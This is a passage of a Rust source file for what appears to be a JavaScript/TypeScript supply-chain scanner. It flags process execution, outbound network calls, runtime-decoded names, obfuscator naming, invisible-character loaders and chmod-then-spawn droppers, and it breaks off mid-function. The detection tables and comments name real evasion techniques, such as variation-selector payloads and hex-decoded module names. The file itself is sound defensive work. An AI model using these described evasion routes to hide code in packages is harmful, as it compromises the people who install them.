//! JavaScript / TypeScript analyzer.
//!
//! Parses a file with oxc and records capability facts: network access, process execution and
//! dynamic code. Two passes: the first learns which local names are bound to which modules
//! (`const cp = require('child_process')`, `import { exec } from 'node:child_process'`), the
//! second records uses of those names and of risky globals.
//!
//! Names are resolved with oxc's semantic analysis, so a binding applies only to uses of that
//! exact declaration: in minified code, `d = require('axios')` in one function says nothing about
//! an unrelated `d` in another. Built-in names (`fetch`, `eval`, ...) count unless that exact
//! declaration holds a module: minifiers never produce those names, so a local `fetch` is a
//! wrapper, and counting it closes an evasion route (`function fetch(u, o) { ... }`).

use std::collections::{BTreeSet, HashMap, HashSet};

use oxc_allocator::Allocator;
use oxc_ast::ast::{
    Argument, ArrayExpressionElement, AssignmentExpression, AssignmentTarget, BindingIdentifier,
    BindingPattern, CallExpression, ComputedMemberExpression, ExportAllDeclaration,
    ExportFromDeclaration, Expression, IdentifierReference, ImportDeclaration,
    ImportDeclarationSpecifier, ImportExpression, ModuleExportName, NewExpression,
    ObjectPropertyKind, Statement, StaticMemberExpression, StringLiteral, TemplateLiteral,
    VariableDeclarator,
};
use oxc_ast_visit::{Visit, walk};
use oxc_parser::Parser;
use oxc_semantic::{Scoping, SemanticBuilder, SymbolId};
use oxc_span::{GetSpan, SourceType, Span};

use crate::model::{Capability, Fact};

/// Result of analyzing one file.
#[derive(Debug, Clone, Default)]
pub struct JsAnalysis {
    pub facts: Vec<Fact>,
    /// Literal module specifiers this file loads (`require('x')`, `import 'x'`).
    pub imports: BTreeSet<String>,
    /// Modules loaded only when a function runs, not when the file loads (Python
    /// `import` inside a function): importing this file doesn't run them.
    pub deferred_imports: BTreeSet<String>,
    /// False if the parser could not produce an AST; facts are then empty.
    pub parsed: bool,
    /// Rust: the crates that code run at program start calls into (`evm_units` for
    /// `evm_units::get_version()` inside a `#[ctor]`): their call-time code runs at start too.
    pub startup_calls: BTreeSet<String>,
    /// Tools this file offers an AI agent (MCP servers, function-calling definitions).
    pub tools: Vec<crate::mcp::Tool>,
}

/// Whether turncoat analyzes this path as JavaScript/TypeScript.
pub fn is_js_path(path: &str) -> bool {
    if path.ends_with(".d.ts") || path.ends_with(".d.mts") || path.ends_with(".d.cts") {
        return false;
    }
    [".js", ".cjs", ".mjs", ".ts", ".cts", ".mts", ".jsx", ".tsx"]
        .iter()
        .any(|ext| path.ends_with(ext))
}

pub fn analyze(path: &str, source: &str) -> JsAnalysis {
    analyze_hosted(path, source, &Host::NONE)
}

/// What runs a module's code besides loading it.
#[derive(Debug, Clone, Copy)]
pub struct Host {
    /// Functions the module exports that the host calls (VS Code calls an extension's
    /// `activate`): their code, and what they call, runs with the module's load-time code.
    pub calls: &'static [&'static str],
    /// Calls that keep the handler they're given for when the user asks (a VS Code command):
    /// a method name, or `object.method` where the object is named so (`ipcMain.handle`).
    pub later: &'static [&'static str],
}

impl Host {
    /// Plain Node: callbacks run with the code around them.
    pub const NONE: Host = Host {
        calls: &[],
        later: &[],
    };
    /// A VS Code extension host: `activate` when the extension activates, `deactivate` when
    /// it stops; a command's handler when the user runs it.
    pub const VSCODE: Host = Host {
        calls: &["activate", "deactivate"],
        later: &["registerCommand", "registerTextEditorCommand"],
    };
    /// An Electron app's main process: what its windows ask for over IPC runs when they ask.
    pub const ELECTRON: Host = Host {
        calls: &[],
        later: &[
            "ipcMain.handle",
            "ipcMain.handleOnce",
            "ipcMain.on",
            "ipcMain.once",
            "ipcMain.addListener",
        ],
    };
}

/// [`analyze`], for a module run by a host (see [`Host`]).
pub fn analyze_hosted(path: &str, source: &str, host: &Host) -> JsAnalysis {
    let mut tried: Vec<SourceType> = vec![first_source_type(path)];
    // Plain `.js` may be CommonJS (top-level `return`) or ESM; try both before giving up.
    if path.ends_with(".js") {
        tried.push(SourceType::cjs());
        tried.push(SourceType::mjs());
    }
    for source_type in tried {
        if let Some(analysis) = analyze_as(source, source_type, host) {
            return analysis;
        }
    }
    JsAnalysis {
        parsed: false,
        ..JsAnalysis::default()
    }
}

fn first_source_type(path: &str) -> SourceType {
    if path.ends_with(".cjs") {
        SourceType::cjs()
    } else if path.ends_with(".mjs") {
        SourceType::mjs()
    } else if path.ends_with(".js") {
        SourceType::unambiguous()
    } else {
        SourceType::from_path(path).unwrap_or_else(|_| SourceType::unambiguous())
    }
}

fn analyze_as(source: &str, source_type: SourceType, host: &Host) -> Option<JsAnalysis> {
    let allocator = Allocator::default();
    let ret = Parser::new(&allocator, source, source_type).parse();
    if ret.fatal_error {
        return None;
    }
    // Aliases can be declared before the names they copy (`let t; ... t = https`), so bind until
    // nothing changes. Each pass only grows the maps, so this terminates; the cap is a backstop.
    let semantic = SemanticBuilder::new().build(&ret.program).semantic;
    let names = Names {
        scoping: semantic.scoping(),
    };
    let mut binder = Binder::new(names);
    for _ in 0..4 {
        binder.changed = false;
        binder.named_sites.clear();
        binder.visit_program(&ret.program);
        if !binder.changed {
            break;
        }
    }

    let lines = LineIndex::new(source);
    let load = LoadModel::new(&ret.program, names, host);
    let mut detector = Detector {
        source,
        lines: &lines,
        names,
        modules: &binder.modules,
        named: &binder.named,
        load: &load,
        facts: Vec::new(),
        imports: BTreeSet::new(),
        deferred_imports: BTreeSet::new(),
        callees: HashSet::new(),
        require_aliases: &binder.require_aliases,
        decoders: &binder.decoders,
    };
    // Named imports of risky functions are facts in their own right (`promisify(exec)` never
    // calls `exec` directly). One runs on import only if load-time code uses the name.
    for site in &binder.named_sites {
        if let Some((cap, api)) = classify(&site.module, &site.export) {
            let later = !load.used_at_load(&site.local);
            detector.push_fact(cap, api, site.span, true, later);
        }
    }
    detector.visit_program(&ret.program);
    for (span, api) in dropper_calls(&ret.program, source, names, &binder.modules, &binder.named) {
        detector.push(Capability::ExecDropped, api, span);
    }
    let Detector {
        mut facts,
        imports,
        deferred_imports,
        ..
    } = detector;
    facts.extend(obfuscation_facts(source, &ret.program, &lines));
    facts.extend(invisible_fact(source, &lines));
    let (tools, mcp_facts) = crate::mcp::JsScan::new(source, &lines).scan(&ret.program);
    facts.extend(mcp_facts);
    Some(JsAnalysis {
        facts,
        imports,
        deferred_imports,
        parsed: true,
        startup_calls: BTreeSet::new(),
        tools,
    })
}

// ---------------------------------------------------------------------------------------------
// Obfuscation
// ---------------------------------------------------------------------------------------------

/// Distinct `_0x1a2b3c`-style names (javascript-obfuscator's default) at or above which a file
/// counts as machine-obfuscated. Minifiers produce short names (`a`, `e`, `t`), never these.
const OBFUSCATOR_NAMES_MIN: usize = 20;
/// Spaces or tabs before a statement, on its own line, that push it out of view.
const PADDING_MIN: usize = 200;

pub const API_OBFUSCATOR_NAMES: &str = "obfuscator-generated names";
pub const API_PADDING: &str = "code pushed out of view by whitespace";
/// A module or property name decoded while the code runs (`r(e("2e2f74..."))`,
/// `process[e(n[3])]`): flatmap-stream's loader (2018) named nothing it used in plain text.
pub const API_DECODED_NAMES: &str = "names decoded at runtime";

#[derive(Default)]
struct ObfuscationScan {
    hex_names: HashSet<String>,
    first_hex: Option<Span>,
    statement_starts: HashSet<u32>,
}

impl<'a> Visit<'a> for ObfuscationScan {
    fn visit_binding_identifier(&mut self, it: &BindingIdentifier<'a>) {
        let name = it.name.as_str();
        if is_obfuscator_name(name) {
            self.first_hex.get_or_insert(it.span);
            self.hex_names.insert(name.to_string());
        }
    }

    fn visit_statement(&mut self, it: &Statement<'a>) {
        self.statement_starts.insert(it.span().start);
        walk::walk_statement(self, it);
    }
}

fn is_obfuscator_name(name: &str) -> bool {
    name.strip_prefix("_0x").is_some_and(|hex| {
        (4..=8).contains(&hex.len()) && hex.bytes().all(|b| b.is_ascii_hexdigit())
    })
}

fn obfuscation_facts(
    source: &str,
    program: &oxc_ast::ast::Program<'_>,
    lines: &LineIndex,
) -> Vec<Fact> {
    let mut scan = ObfuscationScan::default();
    scan.visit_program(program);
    let mut facts = Vec::new();
    if scan.hex_names.len() >= OBFUSCATOR_NAMES_MIN
        && let Some(span) = scan.first_hex
    {
        let (line, column) = lines.position(span.start);
        facts.push(Fact {
            capability: Capability::CodeObfuscated,
            api: API_OBFUSCATOR_NAMES.into(),
            line,
            column,
            snippet: format!(
                "{} distinct `_0x...` names; {}",
                scan.hex_names.len(),
                lines.line_text(source, line)
            ),
            binding_site: false,
            deferred: false,
        });
    }
    facts.extend(padding_fact(source, &scan.statement_starts, lines));
    facts
}

/// Consecutive invisible characters at or above which text counts as a hidden payload.
const INVISIBLE_RUN_MIN: usize = 16;

pub const API_INVISIBLE: &str = "code hidden in invisible characters";

/// Characters that render as nothing: Unicode variation selectors (`U+FE00`-`U+FE0F`,
/// `U+E0100`-`U+E01EF`), tag characters (`U+E0000`-`U+E007F`) and zero-width characters.
/// One alone is ordinary (an emoji's `U+FE0F`); a long run is data no reader can see.
fn is_invisible(c: char) -> bool {
    matches!(c,
        '\u{FE00}'..='\u{FE0F}'
        | '\u{E0100}'..='\u{E01EF}'
        | '\u{E0000}'..='\u{E007F}'
        | '\u{200B}'..='\u{200D}'
        | '\u{2060}'
        | '\u{FEFF}')
}

/// A run of [`INVISIBLE_RUN_MIN`] or more invisible characters: GlassWorm (2025) kept its whole
/// loader in variation selectors inside what looks like an empty string, decoded and `eval`ed it.
pub(crate) fn invisible_fact(source: &str, lines: &LineIndex) -> Option<Fact> {
    let mut run = 0usize;
    let mut start = 0usize;
    let mut best: Option<(usize, usize)> = None;
    for (i, c) in source.char_indices() {
        if is_invisible(c) {
            if run == 0 {
                start = i;
            }
            run += 1;
            if run >= INVISIBLE_RUN_MIN && best.is_none_or(|(_, n)| run > n) {
                best = Some((start, run));
            }
        } else {
            run = 0;
        }
    }
    let (offset, count) = best?;
    let (line, column) = lines.position(offset as u32);
    let begin = source[..offset].rfind('\n').map_or(0, |i| i + 1);
    let end = source[offset..]
        .find('\n')
        .map_or(source.len(), |i| offset + i);
    let visible: String = source[begin..end]
        .chars()
        .filter(|c| !is_invisible(*c))
        .collect();
    Some(Fact {
        capability: Capability::CodeObfuscated,
        api: API_INVISIBLE.into(),
        line,
        column,
        snippet: format!(
            "[{count} invisible characters] {}",
            truncate(visible.trim(), 140)
        ),
        binding_site: false,
        deferred: false,
    })
}

/// A statement that starts after a long run of spaces, with code before it on the same line:
/// the line looks finished and the rest sits far off to the right. Checking statement starts
/// (from the parser) means whitespace inside strings, templates or comments never counts.
pub(crate) fn padding_fact(
    source: &str,
    statement_starts: &HashSet<u32>,
    lines: &LineIndex,
) -> Option<Fact> {
    let bytes = source.as_bytes();
    let mut run = 0usize;
    let mut code_before = false;
    for (i, &b) in bytes.iter().enumerate() {
        if b == b' ' || b == b'\t' {
            run += 1;
            continue;
        }
        if b == b'\n' || b == b'\r' {
            code_before = false;
            run = 0;
            continue;
        }
        if run >= PADDING_MIN && code_before {
            let offset = i as u32;
            if statement_starts.contains(&offset) {
                let (line, column) = lines.position(offset);
                let end = source[i..].find('\n').map_or(source.len(), |e| i + e);
                return Some(Fact {
                    capability: Capability::CodeObfuscated,
                    api: API_PADDING.into(),
                    line,
                    column,
                    snippet: format!("[{run} spaces] {}", truncate(source[i..end].trim(), 140)),
                    binding_site: false,
                    deferred: false,
                });
            }
        }
        run = 0;
        code_before = true;
    }
    None
}

// ---------------------------------------------------------------------------------------------
// Classification tables
// ---------------------------------------------------------------------------------------------

const EXEC_FNS: &[&str] = &[
    "exec",
    "execSync",
    "execFile",
    "execFileSync",
    "spawn",
    "spawnSync",
    "fork",
];
const VM_FNS: &[&str] = &[
    "runInNewContext",
    "runInThisContext",
    "runInContext",
    "compileFunction",
    "Script",
    "SourceTextModule",
];
/// Third-party HTTP clients: any use is outbound network.
const HTTP_CLIENTS: &[&str] = &[
    "axios",
    "node-fetch",
    "cross-fetch",
    "got",
    "undici",
    "request",
    "superagent",
    "needle",
    "phin",
    "ky",
];
/// What an HTTP client exports that makes requests, or makes a client that does (`create`,
/// `extend`, `defaults`: `const api = axios.create()` is how most code reaches `api.post`).
/// Anything else (`axios.interceptors`, `axios.isCancel`, an `on` of an unrelated object
/// that a minifier happened to name like the client) is not a request.
const CLIENT_REQUEST_FNS: &[&str] = &[
    "default",
    "request",
    "get",
    "post",
    "put",
    "patch",
    "delete",
    "del",
    "head",
    "options",
    "fetch",
    "stream",
    "postForm",
    "putForm",
    "patchForm",
    "create",
    "extend",
    "defaults",
];
const GLOBAL_OBJECTS: &[&str] = &["globalThis", "global", "window", "self"];

/// Map `module.export` to a capability. `export` is `default` for calling the module itself.
fn classify(module: &str, export: &str) -> Option<(Capability, String)> {
    let module = module.strip_prefix("node:").unwrap_or(module);
    let base = module.split('/').next().unwrap_or(module);
    let api = || format!("{module}.{export}");
    let hit = |cap: Capability| Some((cap, api()));
    match base {
        "child_process" if EXEC_FNS.contains(&export) => hit(Capability::ExecProcess),
        "http" | "https" if matches!(export, "request" | "get") => hit(Capability::NetOutbound),
        "http2" | "tls" if export == "connect" => hit(Capability::NetOutbound),
        "net" if matches!(export, "connect" | "createConnection" | "Socket") => {
            hit(Capability::NetOutbound)
        }
        "dgram" if export == "createSocket" => hit(Capability::NetOutbound),
        "dns" if export == "lookup" || export == "Resolver" || export.starts_with("resolve") => {
            hit(Capability::NetOutbound)
        }
        "vm" if VM_FNS.contains(&export) => hit(Capability::CodeDynamic),
        _ if HTTP_CLIENTS.contains(&module) && CLIENT_REQUEST_FNS.contains(&export) => {
            let api = if export == "default" {
                format!("{module}()")
            } else {
                api()
            };
            Some((Capability::NetOutbound, api))
        }
        _ => None,
    }
}

/// Modules where computed, non-static property access (`cp[name]`) hides which function runs.
fn sensitive_module_capability(module: &str) -> Option<Capability> {
    let module = module.strip_prefix("node:").unwrap_or(module);
    match module.split('/').next().unwrap_or(module) {
        "child_process" => Some(Capability::ExecProcess),
        "vm" => Some(Capability::CodeDynamic),
        "http" | "https" | "http2" | "net" | "tls" | "dgram" | "dns" => {
            Some(Capability::NetOutbound)
        }
        _ => None,
    }
}

// ---------------------------------------------------------------------------------------------
// Pass 1: bindings
// ---------------------------------------------------------------------------------------------

struct NamedSite {
    module: String,
    export: String,
    span: Span,
    /// The local name it is bound to.
    local: Key,
}

/// What a name refers to: the declaration semantic analysis resolved it to or, for a name
/// declared nowhere in the file (an implicit global), the name itself.
#[derive(Debug, Clone, PartialEq, Eq, Hash)]
enum Key {
    Symbol(SymbolId),
    Global(String),
}

#[derive(Clone, Copy)]
struct Names<'s> {
    scoping: &'s Scoping,
}

impl Names<'_> {
    fn binding(&self, id: &BindingIdentifier<'_>) -> Key {
        match id.symbol_id.get() {
            Some(symbol) => Key::Symbol(symbol),
            None => Key::Global(id.name.to_string()),
        }
    }

    fn reference(&self, id: &IdentifierReference<'_>) -> Key {
        match id
            .reference_id
            .get()
            .and_then(|r| self.scoping.get_reference(r).symbol_id())
        {
            Some(symbol) => Key::Symbol(symbol),
            None => Key::Global(id.name.to_string()),
        }
    }

    /// The name is not declared anywhere in the file, so it is the real global.
    fn is_global(&self, id: &IdentifierReference<'_>) -> bool {
        matches!(self.reference(id), Key::Global(_))
    }

    /// `window.x`, `globalThis.x`, ... UMD wrappers pass these in as parameters, so the names
    /// count even when declared; `self` only as the real global (`var self = this` is common).
    fn is_global_object(&self, id: &IdentifierReference<'_>) -> bool {
        let name = id.name.as_str();
        GLOBAL_OBJECTS.contains(&name) && (name != "self" || self.is_global(id))
    }
}

/// Name -> every module it may hold.
type ModuleBindings = HashMap<Key, BTreeSet<String>>;

struct Binder<'s> {
    names: Names<'s>,
    /// `const cp = require('child_process')`, `import * as cp`, and aliases such as
    /// `const t = isHttps ? https : http` (which binds `t` to both modules).
    modules: ModuleBindings,
    /// name -> (module, export) (`const { exec } = require(...)`, `import { exec }`).
    named: HashMap<Key, (String, String)>,
    named_sites: Vec<NamedSite>,
    /// Other names for `require` (`var r = require`): calls through them load modules.
    require_aliases: HashSet<Key>,
    /// Functions that only decode what they're given (see [`decodes`]).
    decoders: HashSet<Key>,
    changed: bool,
}

impl<'s> Binder<'s> {
    fn new(names: Names<'s>) -> Self {
        Self {
            names,
            modules: HashMap::new(),
            named: HashMap::new(),
            named_sites: Vec::new(),
            require_aliases: HashSet::new(),
            decoders: HashSet::new(),
            changed: false,
        }
    }

    /// `require` itself (by name: CommonJS wrappers pass it in as a parameter) or an alias.
    fn is_require(&self, expr: &Expression<'_>) -> bool {
        match expr.without_parentheses() {
            Expression::Identifier(id) => {
                id.name == "require" || self.require_aliases.contains(&self.names.reference(id))
            }
            _ => false,
        }
    }

    fn note_alias(&mut self, local: Key, value: &Expression<'_>) {
        if self.is_require(value) && self.require_aliases.insert(local.clone()) {
            self.changed = true;
        }
        let decoder = match value.without_parentheses() {
            Expression::FunctionExpression(f) => decoder_function(f, self.names, &self.decoders),
            Expression::ArrowFunctionExpression(f) => decoder_arrow(f, self.names, &self.decoders),
            _ => false,
        };
        if decoder && self.decoders.insert(local) {
            self.changed = true;
        }
    }

    fn bind_modules(&mut self, local: Key, modules: BTreeSet<String>) {
        if modules.is_empty() {
            return;
        }
        let set = self.modules.entry(local).or_default();
        let before = set.len();
        set.extend(modules);
        if set.len() != before {
            self.changed = true;
        }
    }

    /// Modules an expression may evaluate to: `require('m')`, a bound name, or a
    /// conditional/logical choice between those.
    fn module_set(&self, expr: &Expression<'_>) -> BTreeSet<String> {
        let expr = expr.without_parentheses();
        if let Some(module) = require_literal(expr).or_else(|| interop_require(expr)) {
            return BTreeSet::from([module]);
        }
        match expr {
            Expression::Identifier(id) => self
                .modules
                .get(&self.names.reference(id))
                .cloned()
                .unwrap_or_default(),
            Expression::ConditionalExpression(c) => {
                let mut set = self.module_set(&c.consequent);
                set.extend(self.module_set(&c.alternate));
                set
            }
            Expression::LogicalExpression(l) => {
                let mut set = self.module_set(&l.left);
                set.extend(self.module_set(&l.right));
                set
            }
            _ => BTreeSet::new(),
        }
    }

    fn bind_named(&mut self, local: Key, module: &str, export: &str, span: Span) {
        let value = (module.to_string(), export.to_string());
        if self.named.get(&local) != Some(&value) {
            self.named.insert(local.clone(), value);
            self.changed = true;
        }
        self.named_sites.push(NamedSite {
            module: module.to_string(),
            export: export.to_string(),
            span,
            local,
        });
    }
}

impl<'a> Visit<'a> for Binder<'_> {
    fn visit_variable_declarator(&mut self, it: &VariableDeclarator<'a>) {
        if let Some(init) = &it.init {
            let init = init.without_parentheses();
            if let Some(module) = require_literal(init) {
                match &it.id {
                    BindingPattern::BindingIdentifier(id) => {
                        self.bind_modules(self.names.binding(id), BTreeSet::from([module]));
                    }
                    BindingPattern::ObjectPattern(obj) => {
                        for prop in &obj.properties {
                            let Some(export) = prop.key.name() else {
                                continue;
                            };
                            let Some(export) = export.as_js_str().as_str().map(str::to_string)
                            else {
                                continue;
                            };
                            if let Some(local) = binding_identifier(&prop.value) {
                                let local = self.names.binding(local);
                                self.bind_named(local, &module, &export, prop.span);
                            }
                        }
                    }
                    _ => {}
                }
            } else if let Some(member) = init.get_member_expr() {
                // `const exec = require('child_process').exec`
                if let (Some(module), Some(export), BindingPattern::BindingIdentifier(id)) = (
                    require_literal(member.object()),
                    member.static_property_name(),
                    &it.id,
                ) && let Some(export) = export.as_str()
                {
                    self.bind_named(self.names.binding(id), &module, export, it.span);
                }
            } else if let BindingPattern::BindingIdentifier(id) = &it.id {
                // `const t = isHttps ? https : http`, `const a = b`
                let set = self.module_set(init);
                self.bind_modules(self.names.binding(id), set);
                self.note_alias(self.names.binding(id), init);
            }
        }
        walk::walk_variable_declarator(self, it);
    }

    fn visit_assignment_expression(&mut self, it: &AssignmentExpression<'a>) {
        // `transport = isHttps ? https : http` (assignment after a bare `let transport;`)
        if let AssignmentTarget::AssignmentTargetIdentifier(id) = &it.left {
            let set = self.module_set(&it.right);
            self.bind_modules(self.names.reference(id), set);
            self.note_alias(self.names.reference(id), &it.right);
        }
        walk::walk_assignment_expression(self, it);
    }

    fn visit_function(&mut self, it: &oxc_ast::ast::Function<'a>, flags: oxc_semantic::ScopeFlags) {
        if let Some(id) = &it.id
            && decoder_function(it, self.names, &self.decoders)
            && self.decoders.insert(self.names.binding(id))
        {
            self.changed = true;
        }
        walk::walk_function(self, it, flags);
    }

    fn visit_import_declaration(&mut self, it: &ImportDeclaration<'a>) {
        let Some(module) = it.source.value.as_str() else {
            return;
        };
        if let Some(specifiers) = &it.specifiers {
            for spec in specifiers {
                match spec {
                    ImportDeclarationSpecifier::ImportDefaultSpecifier(s) => {
                        self.bind_modules(
                            self.names.binding(&s.local),
                            BTreeSet::from([module.to_string()]),
                        );
                    }
                    ImportDeclarationSpecifier::ImportNamespaceSpecifier(s) => {
                        self.bind_modules(
                            self.names.binding(&s.local),
                            BTreeSet::from([module.to_string()]),
                        );
                    }
                    ImportDeclarationSpecifier::ImportSpecifier(s) => {
                        let export = match &s.imported {
                            ModuleExportName::IdentifierName(n) => n.name.as_str(),
                            ModuleExportName::IdentifierReference(n) => n.name.as_str(),
                            ModuleExportName::StringLiteral(l) => match l.value.as_str() {
                                Some(v) => v,
                                None => continue,
                            },
                        };
                        self.bind_named(self.names.binding(&s.local), module, export, s.span);
                    }
                }
            }
        }
    }
}

fn binding_identifier<'b, 'a>(
    pattern: &'b BindingPattern<'a>,
) -> Option<&'b BindingIdentifier<'a>> {
    match pattern {
        BindingPattern::BindingIdentifier(id) => Some(id),
        BindingPattern::AssignmentPattern(p) => binding_identifier(&p.left),
        _ => None,
    }
}

/// `require('x')` or `` require(`x`) `` with a literal specifier.
fn require_literal(expr: &Expression<'_>) -> Option<String> {
    let Expression::CallExpression(call) = expr.without_parentheses() else {
        return None;
    };
    if !call.is_require_call() {
        return None;
    }
    literal_argument(call.arguments.first()?)
}

/// `new vscode.ShellExecution(cmd)` or `new vscode.ProcessExecution(file, args)`: a VS Code
/// task that runs a command (Nx Console 18.95.0, 2026, ran its payload as one). Matched by
/// name, whatever object holds it: bundlers rename the `vscode` module's binding, and these
/// names belong to the VS Code API alone.
fn vscode_execution(callee: &Expression<'_>) -> Option<&'static str> {
    let name = match callee.without_parentheses() {
        Expression::StaticMemberExpression(m) => m.property.name.as_str(),
        Expression::Identifier(id) => id.name.as_str(),
        _ => return None,
    };
    match name {
        "ShellExecution" => Some("vscode.ShellExecution"),
        "ProcessExecution" => Some("vscode.ProcessExecution"),
        _ => None,
    }
}

/// `vscode.window.createTerminal(...)` (or `window.createTerminal` after destructuring): a
/// terminal, which runs a shell and whatever text is sent to it.
fn is_create_terminal(callee: &Expression<'_>) -> bool {
    let Expression::StaticMemberExpression(m) = callee.without_parentheses() else {
        return false;
    };
    m.property.name == "createTerminal"
        && match m.object.without_parentheses() {
            Expression::StaticMemberExpression(o) => o.property.name == "window",
            Expression::Identifier(o) => o.name == "window",
            _ => false,
        }
}

/// Helpers compilers wrap `require` in to give CommonJS modules ES module shape: TypeScript's
/// `__importStar`/`__importDefault`, esbuild's `__toESM`, Babel's `_interopRequire*`.
const INTEROP_HELPERS: &[&str] = &[
    "__importStar",
    "__importDefault",
    "__toESM",
    "_interopRequireWildcard",
    "_interopRequireDefault",
];

/// `__importStar(require('m'))` and the other [`INTEROP_HELPERS`]: the module `m`, as the
/// compiled form of `import * as x from 'm'`.
fn interop_require(expr: &Expression<'_>) -> Option<String> {
    let Expression::CallExpression(call) = expr else {
        return None;
    };
    let Expression::Identifier(helper) = call.callee.without_parentheses() else {
        return None;
    };
    if !INTEROP_HELPERS.contains(&helper.name.as_str()) {
        return None;
    }
    require_literal(call.arguments.first()?.as_expression()?)
}

fn literal_argument(arg: &Argument<'_>) -> Option<String> {
    match arg {
        Argument::StringLiteral(s) => s.value.as_str().map(str::to_string),
        Argument::TemplateLiteral(t) if t.expressions.is_empty() && t.quasis.len() == 1 => t.quasis
            [0]
        .value
        .cooked
        .and_then(|c| c.as_str())
        .map(str::to_string),
        _ => None,
    }
}

fn literal_expression(expr: &Expression<'_>) -> Option<String> {
    match expr.without_parentheses() {
        Expression::StringLiteral(s) => s.value.as_str().map(str::to_string),
        Expression::TemplateLiteral(t) if t.expressions.is_empty() && t.quasis.len() == 1 => t
            .quasis[0]
            .value
            .cooked
            .and_then(|c| c.as_str())
            .map(str::to_string),
        _ => None,
    }
}

/// Whether `expr` decodes data as it runs: `Buffer.from(x, 'hex' | 'base64')` (and its
/// `.toString()`), `atob(x)`, `String.fromCharCode(101, 118, ...)` spelled out in numbers, or a
/// call to one of `decoders`. `String.fromCharCode(c)` of a variable is a character lookup
/// (jsep's `binary_ops[String.fromCharCode(ch)]`), not a hidden name.
fn decodes(expr: &Expression<'_>, names: Names<'_>, decoders: &HashSet<Key>) -> bool {
    let buffer_from = |callee: &Expression<'_>, arguments: &[Argument<'_>]| {
        let Expression::StaticMemberExpression(m) = callee.without_parentheses() else {
            return false;
        };
        matches!(m.object.without_parentheses(), Expression::Identifier(o) if o.name == "Buffer")
            && m.property.name == "from"
            && arguments
                .get(1)
                .and_then(literal_argument)
                .is_some_and(|enc| {
                    matches!(
                        enc.to_ascii_lowercase().as_str(),
                        "hex" | "base64" | "base64url"
                    )
                })
    };
    match expr.without_parentheses() {
        Expression::CallExpression(c) => match c.callee.without_parentheses() {
            Expression::Identifier(id) => {
                (id.name == "atob" && names.is_global(id))
                    || decoders.contains(&names.reference(id))
            }
            Expression::StaticMemberExpression(m) => {
                buffer_from(&c.callee, &c.arguments)
                    || (m.property.name == "toString" && decodes(&m.object, names, decoders))
                    || (m.property.name == "fromCharCode"
                        && matches!(m.object.without_parentheses(),
                            Expression::Identifier(o) if o.name == "String")
                        && !c.arguments.is_empty()
                        && c.arguments.iter().all(|a| {
                            matches!(a.as_expression(), Some(Expression::NumericLiteral(_)))
                        }))
            }
            _ => false,
        },
        _ => false,
    }
}

/// `function e(r) { return Buffer.from(r, "hex").toString() }`: the body is one `return` of
/// something [`decodes`] recognizes.
fn decoder_function(
    f: &oxc_ast::ast::Function<'_>,
    names: Names<'_>,
    decoders: &HashSet<Key>,
) -> bool {
    match f.body.as_deref().map(|b| b.statements.as_slice()) {
        Some([Statement::ReturnStatement(r)]) => r
            .argument
            .as_ref()
            .is_some_and(|e| decodes(e, names, decoders)),
        _ => false,
    }
}

fn decoder_arrow(
    f: &oxc_ast::ast::ArrowFunctionExpression<'_>,
    names: Names<'_>,
    decoders: &HashSet<Key>,
) -> bool {
    match &f.body {
        oxc_ast::ast::ArrowFunctionBody::FunctionBody(b) => match b.statements.as_slice() {
            [Statement::ReturnStatement(r)] => r
                .argument
                .as_ref()
                .is_some_and(|e| decodes(e, names, decoders)),
            _ => false,
        },
        body => body
            .as_expression()
            .is_some_and(|e| decodes(e, names, decoders)),
    }
}

// ---------------------------------------------------------------------------------------------
// Droppers: a file made executable, then started
// ---------------------------------------------------------------------------------------------

/// Mode bit names that let someone run a file (`stat.S_IXUSR`, `fs.constants.S_IXUSR`).
pub(crate) const EXEC_MODE_NAMES: &[&str] = &[
    "S_IEXEC", "S_IXUSR", "S_IXGRP", "S_IXOTH", "S_IRWXU", "S_IRWXG", "S_IRWXO",
];

/// A `chmod` mode written as text (`755`, `+x`, `u+rwx`) that sets an execute bit.
pub(crate) fn text_mode_executable(mode: &str) -> bool {
    let octal = !mode.is_empty() && mode.chars().all(|c| c.is_digit(8));
    if octal {
        return mode
            .chars()
            .any(|c| c.to_digit(8).is_some_and(|d| d % 2 == 1));
    }
    mode.contains(['+', '='])
        && mode.chars().all(|c| "ugoarwxXst+-=,".contains(c))
        && mode.contains(['x', 'X'])
}

/// A shell command, as the source text of a process call's arguments, that runs `chmod` with
/// an execute bit (`chmod +x f`, `chmod -R 755 d`).
pub(crate) fn chmod_command_sets_exec(text: &str) -> bool {
    let Some((_, rest)) = text.split_once("chmod") else {
        return false;
    };
    rest.split(|c: char| !(c.is_ascii_alphanumeric() || "+-=".contains(c)))
        .find(|w| !w.is_empty() && !w.starts_with('-'))
        .is_some_and(text_mode_executable)
}

/// Process calls that start a file the same function made executable:
/// `fs.chmodSync(p, 0o755)` then `spawn(p, [...])`, following plain assignments. Each
/// function is one scope; the top level is another. Returns each call's span and API.
fn dropper_calls(
    program: &oxc_ast::ast::Program<'_>,
    source: &str,
    names: Names<'_>,
    modules: &ModuleBindings,
    named: &HashMap<Key, (String, String)>,
) -> Vec<(Span, String)> {
    // Nothing is made executable without `chmod` somewhere in the text; most files never
    // mention it, and the scan records what every assignment mentions.
    if !source.contains("chmod") {
        return Vec::new();
    }
    let chmods: Vec<u32> = source
        .match_indices("chmod")
        .map(|(i, _)| i as u32)
        .collect();
    let mut scan = DropScan {
        source,
        names,
        modules,
        named,
        scopes: vec![DropScope::default()],
        found: Vec::new(),
        chmods,
    };
    scan.visit_program(program);
    let top = scan.scopes.pop().unwrap_or_default();
    scan.close(top);
    scan.found
}

#[derive(Default)]
struct DropScope {
    chmodded: HashSet<String>,
    assigns: Vec<(Vec<String>, HashSet<String>)>,
    execs: Vec<(Span, String, HashSet<String>)>,
}

struct DropScan<'s, 'm> {
    source: &'s str,
    names: Names<'s>,
    modules: &'m ModuleBindings,
    named: &'m HashMap<Key, (String, String)>,
    scopes: Vec<DropScope>,
    found: Vec<(Span, String)>,
    /// Where `chmod` occurs in the source, in order.
    chmods: Vec<u32>,
}

impl DropScan<'_, '_> {
    fn scope(&mut self) -> &mut DropScope {
        self.scopes.last_mut().expect("a scope is always open")
    }

    /// Open a function's scope if `chmod` occurs in its text. A function without it can't make
    /// a file executable, and neither can a function inside it, so there is nothing to walk.
    fn open(&mut self, span: Span) -> bool {
        let first = self.chmods.partition_point(|&at| at < span.start);
        let active = self.chmods.get(first).is_some_and(|&at| at < span.end);
        if active {
            self.scopes.push(DropScope::default());
        }
        active
    }

    fn close(&mut self, scope: DropScope) {
        if scope.chmodded.is_empty() {
            return;
        }
        let mut tainted = scope.chmodded;
        loop {
